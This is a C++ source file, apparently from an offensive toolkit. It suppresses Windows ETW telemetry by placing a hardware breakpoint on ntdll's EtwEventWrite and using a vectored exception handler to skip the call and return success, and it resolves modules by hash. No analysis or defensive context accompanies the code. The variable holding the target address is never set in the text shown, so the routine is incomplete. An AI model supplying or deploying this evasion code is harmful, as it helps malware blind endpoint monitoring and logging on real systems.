#include <windows.h>
#include <evntprov.h>
#include <stdio.h>
#include "api_resolver/resolver.h"

static PVOID g_EtwEventWrite = nullptr;
static bool  g_vehInstalled = false;

LONG WINAPI VEHandler(PEXCEPTION_POINTERS pExceptionInfo) {
    if (pExceptionInfo->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP)
        return EXCEPTION_CONTINUE_SEARCH;

    PCONTEXT ctx = pExceptionInfo->ContextRecord;

    if ((ctx->Dr6 & 0x1) &&
        (ctx->Rip == (DWORD64)g_EtwEventWrite || ctx->Rip - 1 == (DWORD64)g_EtwEventWrite)) {
        ctx->Rax = 0;
        ctx->Rip = *(DWORD64*)ctx->Rsp;
        ctx->Rsp += 8;
        ctx->Dr6 = 0;
        return EXCEPTION_CONTINUE_EXECUTION;
    }

    return EXCEPTION_CONTINUE_SEARCH;
}

bool SetHWBP(PVOID Address, int regIndex) {
    CONTEXT ctx = {};
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    HANDLE hThread = GetCurrentThread();

    if (!GetThreadContext(hThread, &ctx))
        return false;

    DWORD_PTR* dr = nullptr;
    if (regIndex == 0) dr = &ctx.Dr0;
    else if (regIndex == 1) dr = &ctx.Dr1;
    else return false;

    *dr = reinterpret_cast<DWORD_PTR>(Address);

    int shift = regIndex * 2;
    ctx.Dr7 = (ctx.Dr7 & ~(0x3ull << shift)) | (0x1ull << shift);

    int rwLenShift = 16 + (regIndex * 4);
    ctx.Dr7 &= ~(0xFull << rwLenShift);

    ctx.Dr6 = 0;

    return SetThreadContext(hThread, &ctx);
}

typedef ULONG (NTAPI* EtwEventWrite_t)(REGHANDLE, PCEVENT_DESCRIPTOR, ULONG, PEVENT_DATA_DESCRIPTOR);

bool etwpatching() {
    if (g_vehInstalled) return true;

    if (!AddVectoredExceptionHandler(1, VEHandler)) {
         
        return false;
    }
    g_vehInstalled = true;

    PVOID hNtdll = GetModuleBaseByHash(H_NTDLL_DLL, false);
    if (!hNtdll) {
        printf("[-] ntdll not found\n");
        return false;
    }

     
    if (!g_EtwEventWrite) {
         
        return false;
    }

     

    if (!SetHWBP(g_EtwEventWrite, 0)) {
         
        return false;
    }

     
    return true;
}